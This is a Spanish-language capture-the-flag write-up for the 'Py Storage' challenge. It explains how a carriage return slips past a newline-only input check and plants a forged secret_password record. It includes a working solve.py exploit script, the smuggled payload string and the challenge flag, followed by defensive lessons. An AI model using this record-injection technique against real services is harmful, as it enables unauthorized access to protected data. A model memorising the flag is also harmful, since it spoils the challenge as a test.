# 100 — Py Storage

- **Categoría:** `misc`
- **Puntos:** `300`
- **ID CTFd:** `140`

## Objetivo

Analizar el servicio de almacenamiento clave-valor en `py-storage_chal.py` (`nc ctf.openpandora.tech 18136`) para autenticar acceso al espacio privado `secret_` y leer `secret_flag`.

## Análisis paso a paso

1. **Separación de líneas en `TextDatabase`:**
   Al insertar pares con `add(key, value)`, el método valida:
   ```python
   if ':' in key or '\n' in key or '\n' in value:
       return False
   ```
   Sin embargo, al leer con `get(key)`, el archivo se abre en modo texto estándar (`open(encoding='utf-8')`), donde el modo de saltos de línea universales de Python (`newline=None` por defecto) divide las líneas tanto en `\n` como en `\r`.

2. **Inyección de registro mediante retorno de carro (`\r`):**
   Enviando una operación `add x a\rsecret_password:pw123`, `add` la acepta porque no contiene `\n` ni `:` en la clave `x`. Al almacenarse en el archivo, `TextDatabase.get('secret_password')` interpreta `secret_password:pw123` como una línea independiente al final del archivo.

3. **Autenticación y lectura de `secret_flag`:**
   `DatabaseCLI._validate_password` compara la contraseña ingresada contra `password_history[-1]`, que ahora vale `'pw123'`. Con ello, el comando `auth pw123 get secret_flag` devuelve la bandera.

## Procedimiento reproducible

1. Guardar y ejecutar `solve.py`:

```python
#!/usr/bin/env python3
import socket

HOST = "ctf.openpandora.tech"
PORT = 18136


def send_req(sock, req: str) -> str:
    sock.sendall((req.encode("utf-8").hex() + "\n").encode("ascii"))
    buf = b""
    while not buf.endswith(b"\n"):
        chunk = sock.recv(4096)
        if not chunk:
            break
        buf += chunk
    return bytes.fromhex(buf.strip().decode("ascii")).decode("utf-8")


def main():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        print("add:", send_req(s, "add x a\rsecret_password:pw123"))
        print("get:", send_req(s, "auth pw123 get secret_flag"))


if __name__ == "__main__":
    main()
```

```bash
python3 solve.py
```

## Resultado

`HVM{w5_py_storage_8b7c04269693}`

## Lecciones aprendidas

- En Python, `open(..., encoding='utf-8')` habilita *universal newlines* por defecto y trata `\r` como delimitador de línea; si la validación de entrada solo prohíbe `\n`, se produce una discrepancia entre escritura y lectura.
- Usar `newline='\n'` explícitamente al abrir archivos de registro plano o emplear un formato estructurado (JSON/SQLite) elimina esta clase de desincronización.
